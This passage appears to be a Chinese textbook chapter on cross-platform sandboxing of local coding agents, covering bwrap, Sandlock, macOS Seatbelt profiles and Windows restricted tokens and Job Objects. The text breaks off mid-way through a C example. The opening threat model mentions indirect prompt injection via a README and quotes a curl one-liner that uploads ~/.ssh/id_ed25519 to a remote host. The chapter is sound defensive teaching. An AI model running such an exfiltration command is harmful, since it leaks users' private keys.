# 第 5 章 跨平台本地进程沙箱——macOS、Windows 与轻量封装工具

> **本章学习目标**
>
> - 拆解 `bwrap`、`nsjail`、`Firejail`、Sandlock 四个 Linux 封装工具各自依赖的内核原语与能力边界；
> - 用 Seatbelt/SBPL 在 macOS 上写出**真实可用**的动态 profile，并说清它与 App Sandbox、Endpoint Security、Virtualization.framework 的分工；
> - 用受限令牌（Restricted Token）、完整性级别（Integrity Level）、Job Object、AppContainer 组合出 Windows 上的等效限制，并指出三者语义上不可通约之处；
> - 设计一个跨三平台的「平台适配层」，明确哪些抽象能力在哪个平台必须降级，以及降级后还剩什么。

## 5.0 开篇：不可信的 `npm install` 要跑在用户的笔记本上

场景很具体：一个本地 Coding Agent（Claude Code、Codex CLI 这一类）跑在开发者自己的机器上。用户让它「修一下这个构建错误」，于是 Agent 决定执行 `npm install`、`make`、`cargo build`、某个 `postinstall.sh`。这些脚本今天还不可信——仓库可能刚被投递了一个恶意 PR，依赖树里某个包刚被人接管，或者 Agent 自己被 README 里的一句话做了间接提示词注入（Indirect Prompt Injection，见第 2 章）。

服务端跑不可信代码很容易做正确的事：MicroVM、Firecracker、根文件系统只读、网络出口白名单，用户不在那台机器上，你怎么限制都不影响他。本地完全不同，三条硬约束同时压过来：

1. **不能要 root。** 用户不会为了一个 CLI 工具在装机步骤里写 `sudo`，更不会接受一个 setuid-root 的辅助程序。所以可用的机制必须全部在非特权路径上成立。
2. **不能拦网络。** 构建要 `pip install`、`npm ci`、`git clone`。把网络全禁掉的沙箱在这里等于自废武功；但全放开，被注入的脚本第一件事就是 `curl -T ~/.ssh/id_ed25519 http://…`——数据外泄（Data Exfiltration）与下载依赖用的是同一条出站路径，这是本章最难的一个矛盾。
3. **不能碰 `~/.ssh`、`~/.aws`、钥匙串。** 本地机器上环境权限（Ambient Authority）的密度高得离谱：一个普通用户进程默认就能读到自己家目录里的全部密钥。Agent 继承的是**真人用户的全部身份**，爆炸半径（Blast Radius）就是那台笔记本。

而三个平台给的弹药完全不对称。Linux 有第 3、4 章那一整套原语：用户命名空间（User Namespace）里凭空得到一个 root，于是能自己 `pivot_root` 换根、用 tmpfs 盖住任意路径、用 Landlock 声明路径权限，全部不需要特权。macOS 只给了一个 Apple 从未打算让第三方用的 Seatbelt：`/usr/bin/sandbox-exec` 与 `man 1 sandbox-exec` 都在，但 profile 语言没有一个字的官方文档，也没有任何资源限额原语。Windows 更糙：它的安全模型是围绕「对象 + 安全描述符」建的，你能做的是造一个身份很空的令牌、把完整性级别调低、再套一个 Job Object，**但你没法对他说「禁止读这个路径」**——他只会反问：那个路径的 DACL 里给了谁？

于是本地 Agent 沙箱的真实工程形态是：**在最弱的平台上仍可表达的策略，才配进抽象层；表达不了的，就明确降级，并把降级写进产品文案。** 这就是本章的路线：5.1 拆 Linux 的四个封装工具，5.2/5.3 拆 macOS 与 Windows 的原生机制与失效模式，5.4 给映射表，5.5 是两个真能跑的包装器（macOS 那份在 macOS 26 / Apple Silicon 上逐条断言实测通过），5.6 复盘两个真实公开案例——它们都指向同一件事：**Agent 能写的路径，就是它的执行入口。**

## 5.1 Linux：无特权封装工具剖析

### 5.1.1 bwrap：用用户命名空间换掉的 SUID

Bubblewrap（`bwrap`，Flatpak 的底层引擎）解决的是一个老问题：`chroot` 需要 root，`pivot_root(2)` 与 `mount(2)` 需要 `CAP_SYS_ADMIN`，那么非特权用户凭什么能换根？

答案是第 3 章的用户命名空间：`clone3(2)`/`unshare(2)` 带 `CLONE_NEWUSER` 在大多数内核上不需要任何特权（`kernel.unprivileged_userns_clone`、`kernel.apparmor_restrict_unprivileged_userns` 之类的发行版开关除外，注意 `CAP_USERNS` 并不是一个 Linux 能力名），而一旦进入新用户命名空间，进程就在**里面**拥有 `CAP_SYS_ADMIN`，于是 mount、`pivot_root`、`--tmpfs` 全都自己做得动。bwrap 的全部魔法就在这里：它先建命名空间，再在里面搭文件系统，最后 `pivot_root` 到一个宿主机看不见的空 tmpfs 上。**无 SUID 不是省了一个步骤，而是把「谁有权搭沙箱」这件事从内核搬进了用户命名空间的边界里**——沙箱搭建逻辑没有特权代码路径，就没有可利用的提权面。某些发行版曾提供 setuid 安装形态作为兜底（给那些关掉非特权用户命名空间的内核），但那会把挂载逻辑塞回特权进程，等于把攻击面还给内核。

参数逐个过一遍（本地 Agent 用得上的那部分，`bwrap(1)` 手册是唯一可靠来源）：

| 参数 | 机制 | 本地 Agent 为什么需要它 |
| --- | --- | --- |
| `--ro-bind SRC DEST` | 只读绑定挂载（`MS_BIND` + 重挂只读） | `/usr`、`/lib` 只读可见；更常见的写法是 `--ro-bind / /` 一把梭，把整个根只读，再开例外 |
| `--bind SRC DEST` | 可写绑定挂载 | 唯一的工作区例外：`--bind "$PWD" "$PWD"` |
| `--tmpfs DEST` | 在 DEST 挂一个空 tmpfs | **屏蔽路径的正解**：把 `$HOME` 或 `~/.ssh` 盖成空目录，连「存在性」都不泄漏；`--size` 可给上限 |
| `--dev DEST` | 挂新的 devtmpfs | 只暴露标准设备节点，避免 `/dev/sda`、`/dev/mem` 透传 |
| `--proc DEST` | 挂新的 procfs | 配合 PID 命名空间，否则 `/proc` 还写着宿主机的进程 |
| `--unshare-all` | 等价 `--unshare-user-try --unshare-ipc --unshare-pid --unshare-net --unshare-uts --unshare-cgroup-try` | 一行拿全隔离；`--unshare-user` 单独再写一次可让「用户命名空间不可用」变成硬失败而不是静默降级 |
| `--share-net` | 撤销前面 `--unshare-all`/`--unshare-net` 的网络隔离 | 关键取舍：默认保留网络以便拉依赖，靠 5.4 的代理收口 |
| `--disable-userns` | 把 `user.max_user_namespaces` 写成 1 并进入一个嵌套用户命名空间 | 否则沙箱里的「命名空间内 root」可以再建一个用户命名空间，重排文件系统，把外面挡掉的东西挂回来 |
| `--new-session` | `setsid()`，脱离控制终端 | 终端是本地场景特有的攻击面：不脱开就要靠 seccomp 禁 `TIOCSTI`，否则沙箱内进程能往用户的终端里塞按键（手册明确点了 CVE-2017-5226） |
| `--die-with-parent` | `prctl(PR_SET_PDEATHSIG)` + 逐级 SIGKILL | 熔断开关（Kill Switch）：Agent 崩了/用户按 Ctrl-C，不能留一堆构建进程在后台烧 CPU |
| `--clearenv` / `--setenv` | 清空并重置环境（`PWD` 例外） | 父 shell 里常年躺着 `AWS_ACCESS_KEY_ID`；不清就等于把凭据打进沙箱 |
| `--chdir` / `--hostname` | `chdir(2)` / UTS 主机名 | 稳定预期，避免工具行为随宿主机主机名漂移 |
| `--seccomp FD` / `--add-seccomp-fd FD` | 加载已编译的 cBPF 程序 | bwrap 自己不带任何 seccomp **策略**，只提供入口；策略由调用方编译（见第 4 章） |
| `--json-status-fd FD` | 每行一个 JSON：`child-pid` + 命名空间 ID，退出时 `exit-code` | Agent Harness 拿子进程身份和退出码的正规通道，不用去猜 pid |

完整命令（把「工作区可写、其余只读、家目录不可见、终端脱开」写全）：

```bash
bwrap \
  --ro-bind / / \
  --dev /dev --proc /proc \
  --tmpfs /tmp --tmpfs /var/tmp \
  --tmpfs "$HOME" \
  --bind "$PWD" "$PWD" \
  --unshare-all --unshare-user --share-net \
  --disable-userns --hostname sandbox \
  --new-session --die-with-parent \
  --clearenv --setenv HOME "$PWD/.sandbox-home" --setenv PATH "$PATH" \
  --chdir "$PWD" \
  -- npm ci
```

顺序有讲究：bwrap 严格按命令行顺序应用挂载，所以 `--tmpfs "$HOME"` 必须写在 `--bind "$PWD" "$PWD"` **之前**，否则当工作区本身就在家目录下时，先把工作区绑好、再拿 tmpfs 盖住父目录，工作区就消失了。另外 `--clearenv` 之后必须显式 `--setenv PATH`，否则 `npm` 都找不到。

三个容易被忽略的边界条件：

- **bwrap 不做资源限制。** 它不碰 cgroup v2 的 `memory.max`/`pids.max`。实践里套一层 `systemd-run --user --scope -p MemoryMax=1G -p TasksMax=128 -p CPUQuota=200%`，或者自己写 cgroup（见第 3 章）。
- **`--dev /dev` 在无 devtmpfs 的环境（某些容器内）会失败**，退路是 `--dev-bind /dev /dev`，但那会把设备节点透传进去，是明确的能力降级。
- **发行版开关会直接关掉这套机制。** Ubuntu 24.04 默认 `kernel.apparmor_restrict_unprivileged_userns=1`，只允许有 AppArmor profile 的程序建非特权用户命名空间；Debian 系另有 `kernel.unprivileged_userns_clone` 的历史包袱。本地 Agent 在这类机器上要么随包提供一个 profile，要么在启动自检里明确报「本平台沙箱不可用」并拒绝以不安全方式继续——**静默降级比没有沙箱更糟**。

### 5.1.2 nsjail、Firejail、Sandlock：三种封装哲学

**nsjail**（Google 开源）走的是「配置驱动的一次性沙箱」路线：一个 `--config x.cfg`（Protocol Buffers 文本格式）里声明挂载表、命名空间、`rlimit`、cgroup 控制器、网络与 seccomp 策略，进程跑完即弃。它的 README 把典型用途写成「用另一个二进制来沙箱化编译/测试步骤（`cc`/`as`）」，公开版本则是 CTF 平台与模糊测试（fuzzing）基础设施的常客——这两类负载和本章的 Agent 高度同构：不可信、短时、要能限资源。代价是策略是一份外部 cfg，网络命名空间要 `net.ipv4.ping_group_range` 之类额外配合，而「按工作区动态生成策略」不如 bwrap 顺手。

**Firejail** 走的是「桌面应用 profile」路线：`firejail firefox` 会去读 `/etc/firejail/firefox.profile` 与 `~/.config/firejail/firefox.profile`，用 `--private` 给一个空白家目录、用网络命名空间加默认路由做隔离、默认开 seccomp，`--cpu/--memory/--timeout` 提供粗粒度限额。它的产品假设是「我知道要跑哪个应用」，而且历史上默认以 setuid-root 安装。这两点对本地 Agent 都不合适：要跑的命令是任意组合，不能预先写 profile；不能要 setuid。

**Sandlock**（Rust，Multikernel 项目，Apache-2.0）代表新一代范式：**声明式 policy 对象 + 内核尽力执行 + 用户态 supervisor 兜底**。文件系统与网络规则尽量下沉给 Landlock（逐次访问时判定，免疫 TOCTOU），syscall 交给默认黑名单 + `seccomp-bpf`，Landlock 表达不了的判断（目标 IP、HTTP 路径）才交给常驻 supervisor 经 seccomp 用户态通知（User-Notification，见第 4 章）裁决。CLI、TOML profile、Rust/Python/Go SDK 是同一个 policy 对象的四种写法：

```bash
# 只读系统目录、工作区可写、443 端口出网站点白名单、限额 512M / 20 进程 / 30 秒
sandlock run -r /usr -r /lib -r /etc -w "$PWD" --max-disk 2G \
  --net-allow ':443' --net-deny 10.0.0.0/8 \
  -m 512M -P 20 -t 30 -- npm ci

# 反向生成策略：先观察真实构建，再落成 profile
sandlock learn --collapse -o build.toml -- npm ci
```

`learn` 这个子命令值得注意：它把「profile 写不全」这件事从缺陷变成了工程流程（跑一遍，看真实访问集，再生成策略）。代价是它的完整能力依赖较新的 Landlock ABI（官方口径是 Linux 6.12 起才是严格默认档位），且默认形态带一个常驻 supervisor 进程——supervisor 自己也进了 TCB，需要 `--no-supervisor` 之类的嵌套模式来收它。

| 维度 | bwrap | nsjail | Firejail | Sandlock |
| --- | --- | --- | --- | --- |
| 核心原语 | user/mount/pid/net 命名空间 + bind/tmpfs | 同左 + 配置化 | 命名空间 + bind + 应用 profile | Landlock + seccomp-bpf + seccomp unotify |
| 需要 root | 否（需非特权用户命名空间可用） | 否（部分网络配置需配合） | 历史上默认 setuid-root | 否 |
| 路径策略表达 | 挂载视图（盖 tmpfs） | 挂载视图 | 挂载视图（profile 预置） | 内核逐次判定（allow/deny 都支持） |
| seccomp 策略 | 无（`--seccomp FD` 自备） | 内置可配置 | 默认开启 | 内置默认黑名单 |
| 资源限额 | ✗（自备 cgroup） | rlimit + cgroup 控制器 | `--cpu/--memory/--timeout` | `--max-memory/-P/--cpu/--max-disk/--timeout` |
| 动态策略友好度 | 高（命令行拼装） | 中（外部 cfg） | 低（应用 profile） | 高（CLI/TOML/SDK 同构） |
| 典型负载 | Flatpak、本地 Agent 包装 | 一次性构建/测试、fuzzing、CTF | 桌面应用隔离 | AI Agent、CI、按请求执行 |
| 主要失效模式 | 视图搭漏（`/proc`、设备、嵌套 userns） | 配置漂移、策略过宽 | 预置 profile 与真实负载不匹配 | 依赖新内核 ABI；supervisor 入 TCB |

**结论**：本地 Coding Agent 的默认实现选 bwrap 是工程判断而非情感判断——动态拼装、零配置、纯非特权、Flatpak 十年实战；但必须自带 cgroup 限额与 seccomp 策略，否则只是「视图很干净，syscall 面全裸」。

## 5.2 macOS：Seatbelt、App Sandbox 与那层没有文档的 MAC

### 5.2.1 sandbox-exec 与 SBPL

macOS 上唯一能「给一条任意命令临时套壳」的机制是 `/usr/bin/sandbox-exec`。它的处境很微妙：Apple 从未公开支持 SBPL（Sandbox Profile Language）给第三方使用——`man 1 sandbox-exec` 存在但只字不提语法，公开 API `sandbox_init(3)` 只接受 Apple 内置的 profile 名与少数几个能力开关；然而从浏览器、办公套件到今天的本地 Agent，几乎所有需要在用户机器上限制子进程的产品都在用它。这意味着：**没有兼容性承诺，语法随版本漂移，出问题没有工单可提。** 这是选型时必须写进风险清单的事实，而不是技术细节。

SBPL 是 S 表达式的 S 语言。逐行看一个可用的最小 profile（本章 5.5 的脚本生成的就是它的参数化版本）：

```commonlisp
(version 1)                     ; 语言版本，必须是第一条；不写则按旧模式解析
(allow default)                 ; 骨架：本 profile 未匹配到的操作一律放行

;; 屏蔽敏感路径的读取。macOS 比较的是符号链接解析之后的路径，
;; 所以 /tmp 下的路径要写成 /private/tmp，且必须是真实解析过的绝对路径
(deny file-read*  (regex #"^/Users/dev/\.ssh(/|$)"))
(deny file-write* (regex #"^/Users/dev/\.ssh(/|$)"))

;; 写入收口：禁止在工作区之外创建新文件（保留 /dev/null 等已存在节点）
(deny file-write-create (require-not (subpath "/Users/dev/proj")))

;; 网络：默认全禁，只允许本地代理端口（详见 5.4）
(deny network* (require-not (remote tcp "localhost:8080")))
```

- **操作名（operation）** 带后缀通配：`file-read*` 覆盖 `file-read-data`/`file-read-metadata`/`file-read-xattr`，`file-write*` 覆盖 `file-write-create`/`-data`/`-mode`/`-setugid`；此外还有 `process-exec*`、`process-fork`、`process-info*`、`file-map-*`、`mach-lookup`、`ipc-posix-shm`、`sysctl-read`、`iokit-open`、`signal`、`network-outbound/-inbound/-bind` 等。
- **过滤器（filter）** 是路径/目标的匹配器：`literal`（精确）、`subpath`（目录前缀）、`prefix`（字符串前缀）、`regex #"…"`（正则）、`device`、`remote tcp "host:port"`（网络远端，主机名只接受 `*` 或 `localhost`，实测写 `127.0.0.1` 直接报 `host must be * or localhost in network address`），组合器为 `require-all`/`require-any`/`require-not`。
- **`allow default` / `deny default`** 设定的是「本 profile 没匹配到时的默认动作」，二者只能选一，混用没有意义。

**这里有一个必须实测才知道的坑，而它的真身比「某种过滤器写法不生效」朴素得多：路径规范化。** 本章脚本在 macOS（Apple Silicon，`/usr/bin/sandbox-exec`）上逐条重跑发现，`allow default` 骨架下 `subpath`、`literal`、`regex`、`require-any` 这些过滤器**都能**正常触发 deny——只要对象是符号链接解析之后的规范路径：`(deny file-read* (subpath "/private/etc/hosts"))`、`(literal "/private/etc/hosts")`、`(regex #"^/private/etc/hosts$")`、`(require-any (subpath "/private/etc/hosts") (subpath "/etc/hosts"))` 实测全部返回 `Operation not permitted`。真正「不生效」的是未规范化的路径：`/etc` 是指向 `/private/etc` 的符号链接，`(subpath "/etc/hosts")`（写成 `literal`/`regex` 也一样）匹配不上 MAC 实际比对的对象，`cat /etc/hosts` 照样成功。也就是说，本节开头反复强调的「MAC 比较的是符号链接解析之后的路径」才是这里唯一的变量，过滤器形态根本无关。顺带纠正两个讹传：`(deny … (with report) …)` 对任何 deny 一律解析失败（`report modifier does not apply to deny action`），不存在「加到 `subpath` 能拒、加到 `file-write*` 才报错」的区别；`require-any`/`require-all` 包裹的 deny 也照常执行。**可行的纪律因此只有一条：生成 profile 前先把每个路径 `pwd -P` 解析成规范绝对路径（本章脚本的 `real_partial` 正是为此），此后过滤器形态按语义自由选——屏蔽一棵子树用 `subpath`，只挡一个文件用 `literal`，`(deny file-write-create (require-not (subpath W)))` 这类组合也完全可用。**

这条实测结论本身就是本章的一个论点：**profile 是代码，没有文档的代码要靠测试来锁。**

### 5.2.2 底层：TrustedBSD MAC 与 sandboxd

Seatbelt 是内核 TrustedBSD MAC（Mandatory Access Control）框架上的一个策略模块：策略以 `mac_policy_ops` 的形式挂在 vnode、vnode 标签、进程、信号、iokit 等钩子上，检查发生在 VFS 与 IPC 路径内部（而不是靠 ptrace 之类的用户态拦截），因此**它无法被被沙箱进程绕过，也无法被 `LD_PRELOAD` 式的手法绕过——但判定用的是路径与 Mach 服务名这类"名字"，不是能力句柄**。这正是全书主线二的对照案例：Seatbelt 仍然在「按名字判访问」的范式里，而 Landlock 与 WASI 预打开目录（Preopened Directory）已经在「持有句柄才可访问」的范式里（见第 4、13 章）。

失效模式与攻击面，按本地 Agent 的实际风险排序：

- **profile 编译与违规裁决由 `sandboxd` 参与**，违规在统一日志里以 `Sandbox: <proc>(<pid>) deny(1) file-read-data <path>` 形式出现，返回给应用的是 `EPERM`（`Operation not permitted`）。这个日志是排查 profile 的唯一可靠通道（`log stream --predicate 'eventMessage CONTAINS "deny"'`）。
- **拒绝读会泄漏存在性。** macOS 给的是 `EPERM`（"知道有但不给读"），Linux 用 tmpfs 盖住给的是 `ENOENT`（"假装不存在"）——同一个抽象能力，两种可观察行为，会直接改变被沙箱程序（和攻击者）的行为。
- **存在性之外还有符号链接。** MAC 的 vnode 级检查作用在解析之后的对象上，所以「工作区里放一个指向 `~/.ssh/authorized_keys` 的软链接」并不能白送一次写入；但工作区里可写的目录项、权限位、内容仍然是攻击面。生成 profile 时把所有路径 `pwd -P` 解析掉，别把语义赌在内核上。
- **白名单骨架很难写对。** 改成 `(deny default)` 之后，`/bin/sh` 可能连启动都不成功：需要 `process-exec`、`process-fork`、`sysctl-read`、若干 `mach-lookup`、`ipc-posix-shm`、`file-map-*`，还要放行 dyld 共享缓存所在路径（现代 macOS 上它在 `/System/Volumes/Preboot/Cryptexes/OS/…` 下，只放开 `/System/Library` 会撞墙）。这正是本地 Agent 普遍选「默认放行 + 精确 deny」的原因——**安全强度换在了可用性上，必须在别处补（网络收口 + 人工确认写操作）。**
- **没有资源原语。** Seatbelt 不管内存、CPU、进程数。能用的只有 `setrlimit(2)` 系列（`RLIMIT_AS`、`RLIMIT_NPROC`、`RLIMIT_CPU`），它是**每进程**的，不跨进程树聚合，一个 fork 出几十个短命子进程的构建照样能把机器拖死。

### 5.2.3 App Sandbox、TCC、Endpoint Security、Virtualization.framework 的分工

**App Sandbox + Entitlements** 是给「打包上架的 GUI 应用」准备的：`com.apple.security.app-sandbox` 打开沙箱，`com.apple.security.network.client`、`com.apple.security.files.user-selected.read-only`、`com.apple.security.temporary-exception.files.home-relative-path.read-only` 这些能力位（entitlement）在签名里声明，由 `amfid`/内核校验签名后翻译成一份 Seatbelt profile。它对本章场景没有直接用处：你无法用它给一条任意 shell 命令套壳，它的粒度也是「应用」而不是「一次执行」。**但它的能力位思想值得抄**：把「这次执行需要什么」写成一份签名/固定来源的声明，而不是散落在字符串拼接里。

**TCC（Transparency, Consent and Control）** 是与沙箱正交的第二道闸：桌面/文稿/下载、钥匙串、通讯录、麦克风等由 `tccd` 按「责任进程（responsible process）」判定并落到 TCC.db。两个后果必须知道：其一，Seatbelt 放行不等于用户授权；其二，**TCC 的判定沿"责任链"上溯，Agent 已经拿到的权限会白送给它派生的每一个子进程**——FruitFly 这类早期无 root 恶意软件就是靠调用系统的 `osascript` 借用责任链上的权限。所以本地 Agent 若持有完全磁盘访问（Full Disk Access），它对不可信构建脚本的隔离就只能靠 Seatbelt 与写入收口，TCC 在这里帮不上忙。

**Endpoint Security 框架（ESF）** 是「谁来观察和阻断整个系统」的正确位置，也是 EDR 产品的地基：引入于 macOS 10.15。客户端是一个系统扩展（System Extension），需要 `com.apple.developer.endpoint-security.client` 权限、Apple 侧批准与用户在「隐私与安全性」里的放行；代码里 `es_new_client()` 建客户端、`es_subscribe()` 订事件，事件分两类——`ES_EVENT_TYPE_NOTIFY_*` 只通知，`ES_EVENT_TYPE_AUTH_*` 必须应答，用 `es_respond_auth_result()` 回 `ES_AUTH_RESULT_ALLOW/DENY` 就是**阻断**。消息里的进程身份是 `audit_token_t`（OpenBSM 审计令牌，`audit_token_to_pid()` 转换），这也是 macOS 上任何可靠审计轨迹都要走 audit 语义而不是裸 pid 的原因。它给本地 Agent 的价值是宿主机侧的审计轨迹（Audit Trail）与「Agent 之外的第二双眼睛」（呼应第 18 章）；代价是签名与批准门槛、系统级信任成本，以及 AUTH 事件超时后按默认动作处理的可用性风险。定位：**观察与取证用它，隔离靠它太重。**

**Virtualization.framework**（macOS 11 起）是强隔离兜底：`VZVirtualMachineConfiguration` + Hypervisor.framework 起一个真正带 EL2 边界的 Guest，`VZVirtioNetworkDeviceAttachment` 系列可选 NAT（`VZNATNetworkDeviceAttachment`）、桥接（`VZBridgedNetworkDeviceAttachment`）或直接把一个套接字文件描述符交给 virtio-net（`VZFileHandleNetworkDeviceAttachment`）——后者正是把 Guest 出站流量收口到宿主机可控通道的钩子：要么用 vmnet.framework 的模式，要么在宿主机侧用 Network Extension 建一个 utun，再把它的 fd 递进去。Red Hat 维护的 `vfkit` 就是这个思路的命令行 VMM（virtio-fs 共享工作区、vsock 做控制通道，Podman/CodeReady 系工具链在用）。**一句话定位：当你的威胁模型是「本地跑的可能是针对性 0day」时，Seatbelt 挡不住，Virtualization.framework 才挡得住；它的代价是一次冷启动与一份工作区挂载的语义损失（详见第 14 章 virtio-fs 的坑）。**

```mermaid
flowchart TD
    U["用户终端 / IDE"] --> A["本地 Agent<br/>主进程<br/>持 TCC 授权"]
    A -->|"生成 SBPL"| H["sandbox-exec<br/>子进程"]
    subgraph SB["Seatbelt 沙箱"]
        H --> B["不可信构建脚本<br/>npm ci / make"]
    end
    B -->|"syscall"| MAC["TrustedBSD MAC<br/>vnode/ipc/<br/>signal"]
    MAC -->|"deny → EPERM"| K["XNU 内核"]
    MAC -.->|"违规裁决"| SD["sandboxd"]
    MAC -.->|"违规日志"| LOG["统一日志<br/>Sandbox deny"]
    A -.->|"TCC 判定"| TCC["tccd"]
    TCC -.->|"桌面/稿/<br/>钥匙串"| K
    EXT["Endpoint<br/>Security<br/>系统扩展"] -.->|"ES 事件"| K
    VZ["强隔离兜底<br/>Virtualization.<br/>framework<br/>vfkit"]
    A -.->|"迁入 Guest"| VZ
    VZ -.->|"vsock/utun"| K
    TCC ~~~ VZ
    SD ~~~ EXT
```

| 机制 | 能给任意命令临时套壳 | 粒度 | 需要签名/批准 | 资源限额 | 本地 Agent 的定位 |
| --- | --- | --- | --- | --- | --- |
| Seatbelt / `sandbox-exec` | ✅ | 路径 + Mach 服务 + 网络 | ❌ | ❌ | 主隔离层（默认放行 + 精确 deny） |
| App Sandbox / Entitlements | ❌（只限打包应用） | 应用 + 能力位 | ✅（签名/公证） | ❌ | 抄它的能力位声明思想 |
| TCC | ❌ | 用户数据类别 | ✅（用户批准） | ❌ | 与沙箱正交；注意责任链继承 |
| Endpoint Security | ❌（系统级观察者） | 事件类型 | ✅（Apple + 用户 + 系统扩展） | ❌ | 审计轨迹与兜底阻断 |
| Virtualization.framework | ✅（但整轮搬进 Guest） | 虚拟机 | ❌（本地可用） | ✅（vCPU/内存配额） | 高价值目标/不可信 0day 场景的兜底 |

## 5.3 Windows：身份、完整性与进程树

### 5.3.1 完整性级别：唯一像 MAC 的那一层

完整性级别是 Windows 上最接近强制访问控制的东西（Vista 起），实现为一个特殊 SID 前缀 `S-1-16-<rid>` 上的标签，对象侧在安全描述符里放一条完整性级别的 ACE，并用 `SE_GROUP_POLICY_READ_UP`/`WRITE_UP`/`EXECUTE_UP` 收紧方向。默认语义是**低完整性可以读高的，但不能写高的**（UIPI，用户界面特权隔离把同一套规则用到跨进程窗口消息上）。

| 完整性级别 | SID | 典型运行位置 | 可写位置 |
| --- | --- | --- | --- |
| System | `S-1-16-16384` | 系统服务 | 几乎全部 |
| High | `S-1-16-12288` | 提权后的管理员进程 | 用户可写处 + 部分系统区 |
| Medium | `S-1-16-8192` | 普通桌面应用（含 Agent 主进程） | 用户配置文件（受 ACL 约束） |
| Low | `S-1-16-4096` | IE 保护模式、Chromium GPU 进程 | `%LOCALAPPDATA%\Low`、`HKCU\Software\AppDataLow` |
| Untrusted | `S-1-16-0` | Chromium 渲染进程 | 仅显式放行者 |

命令行侧的自检与设置（`icacls` 的标签写法对目录要带 `(OI)(CI)` 继承）：

```powershell
# 看当前登录令牌的完整性级别
whoami /groups | Select-String "Mandatory"

# 把目录标成低完整性（(OI)(CI) = 容器+对象继承），验证低 IL 进程写不进去
icacls C:\work\proj /setintegritylevel (OI)(CI)L

# 给某个 AppContainer 授予目录读写（SID 见 5.3.3）
icacls C:\work\proj /grant *S-1-15-2-<hash>:(OI)(CI)(RX,W)
```

关键局限要说白：**完整性级别只管写方向**（默认策略下 `NO_READ_UP` 未设），所以「禁止读 `~/.ssh`」在这层根本不存在；把敏感目录标成 High 只挡住 Agent 主进程（Medium）的**写入**（write-up），并不挡读取——低完整性仍可读高完整性对象。要真正挡读必须结合对象 ACL，或给令牌显式开启 `NO_READ_UP`（如 Chromium 的 `HardenTokenIntegrityLevelPolicy`），否则误伤面与预期不符。

### 5.3.2 受限令牌与 Job Object

`CreateRestrictedToken()` 造的是一份「身份变窄」的令牌，三组开关：`DISABLE_MAX_PRIVILEGE` 丢掉绝大多数特权（privilege）；`LUA_TOKEN` 让原本以完整管理员令牌启动的进程退回标准用户视图；真正决定访问结果的是**受限 SID 列表**——访问检查时，写类权限必须让 SID **同时**出现在令牌的启用组列表**和**受限 SID 列表里才算通过，因此放一个用户永远不持有的 SID 进去（经典写法是「受限代码」SID `S-1-5-12`（Restricted Code，Chromium 的 `WellKnownSid::kRestricted` 就是它；别与终端服务用户 `S-1-5-13` 混淆，RDP 登录的令牌里反而可能带着后者），或干脆用 Chromium 最严档的 `S-1-0-0`/World）就把写访问整体清零；`WRITE_RESTRICTED` 标志则把这条双列表规则只作用于写，保留读。另一种更省事的写法是把 SID 标成**仅拒绝（deny-only）**：它在访问检查里只是否决项，不能用来授予。

Chromium 的 Windows 沙箱是这套机制最好的教科书。它明确声明「只用用户态，不装内核驱动，不需要管理员」，核心是四件东西的组合：受限令牌 + Job Object + 独立桌面（Desktop）+ 完整性级别。最严档令牌长这样（照它的文档）：常规组只留 Logon SID，其余全部 deny-only；受限组放 `S-1-0-0`；特权为空；完整性级别 `S-1-16-0`（Untrusted）。它的 `TokenLevel` 枚举给了从松到紧的档位（`USER_UNPROTECTED` → `USER_RESTRICTED_SAME_ACCESS` → `USER_RESTRICTED_NON_ADMIN` → `USER_INTERACTIVE` → `USER_LIMITED` → `USER_LOCKDOWN`），`JobLevel` 四档（`kUnprotected`→`kLockdown`）。两个细节特别值得抄进本地 Agent：

- **两段引导（`LowerToken()`）**：进程刚起来时用一份较宽的「初始令牌」（挂在主线程上的模拟令牌），让加载器与 CRT 把该读的读完，`main()` 里初始化完成后调 `LowerToken()` 永久降级为锁定令牌——文档还专门警告：降级前必须把用初始令牌拿到的敏感句柄全部关掉，**泄漏的句柄等于逃逸通道**。任何「先装配再收口」的实现都会撞上同一个问题。
- **令牌的默认 DACL 会传染到进程创建的对象**。Chromium 因此把默认 DACL 也锁死。Firefox 内容进程当年正是栽在这里：默认 DACL 配得过宽，导致沙箱内进程能造出可被滥用的对象，即 CVE-2020-12388（Project Zero 有完整分析）。

Job Object 是 Windows 上唯一干净的**进程树**原语，语义上等于 Linux 的 pid 命名空间 + cgroups 的合体（但更弱）：

```c
/* restricted_probe.c —— 受限令牌 + Job Object 最小实验
 * 目标：Windows 10+；构建：cl restricted_probe.c advapi32.lib user32.lib
 * 或 MinGW：gcc restricted_probe.c -ladvapi32 -o restricted_probe.exe
 * 权限：非特权即可（降低自身完整性级别不需要 SeTcbPrivilege）
 */
#include <windows.h>
#include <stdio.h>

static void die(const char *what) { fprintf(stderr, "%s: %lu\n", what, GetLastError()); exit(1); }

int main(void) {
    HANDLE tok = NULL, restricted = NULL, job = NULL;
    PSID restricted_sid = NULL, low_label = NULL;

    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_ADJUST_DEFAULT | TOKEN_ADJUST_GROUPS,
                          &tok)) die("OpenProcessToken");

    /* 1) 受限 SID：对象 DACL 里不会给它权限 => 写访问实际清零 */
    if (!ConvertStringSidToSidA("S-1-5-12", &restricted_sid)) die("ConvertStringSidToSidA");
    SID_AND_ATTRIBUTES sa = { restricted_sid, 0 };
    if (!CreateRestrictedToken(tok, DISABLE_MAX_PRIVILEGE | WRITE_RESTRICTED,
                               0, NULL, 0, NULL, 1, &sa, &restricted))
        die("CreateRestrictedToken");

    /* 2) 完整性级别降到 Low：S-1-16-4096 */
    if (!ConvertStringSidToSidA("S-1-16-4096", &low_label)) die("low label sid");
    TOKEN_MANDATORY_LABEL tml = { { low_label, SE_GROUP_INTEGRITY } };
    if (!SetTokenInformation(restricted, TokenIntegrityLevel, &tml, sizeof(tml)))
        die("SetTokenInformation");

    /* 3) 降到本进程（必须在任何 CreateProcess 之前完成） */
    if (!SetThreadToken(NULL, restricted)) die("SetThreadToken");

    /* 4) Job Object：限额 + 熔断；必须把进程真正放进 Job 才生效 */
    job = CreateJobObjectA(NULL, NULL);
    if (!job) die("CreateJobObjectA");
    JOBOBJECT_EXTENDED_LIMIT_INFORMATION jel = {0};
    jel.BasicLimitInformation.LimitFlags =
        JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE | JOB_OBJECT_LIMIT_ACTIVE_PROCESS |
        JOB_OBJECT_LIMIT_PROCESS_MEMORY;
    jel.BasicLimitInformation.ActiveProcessLimit = 32;
    jel.ProcessMemoryLimit = 512u << 20;
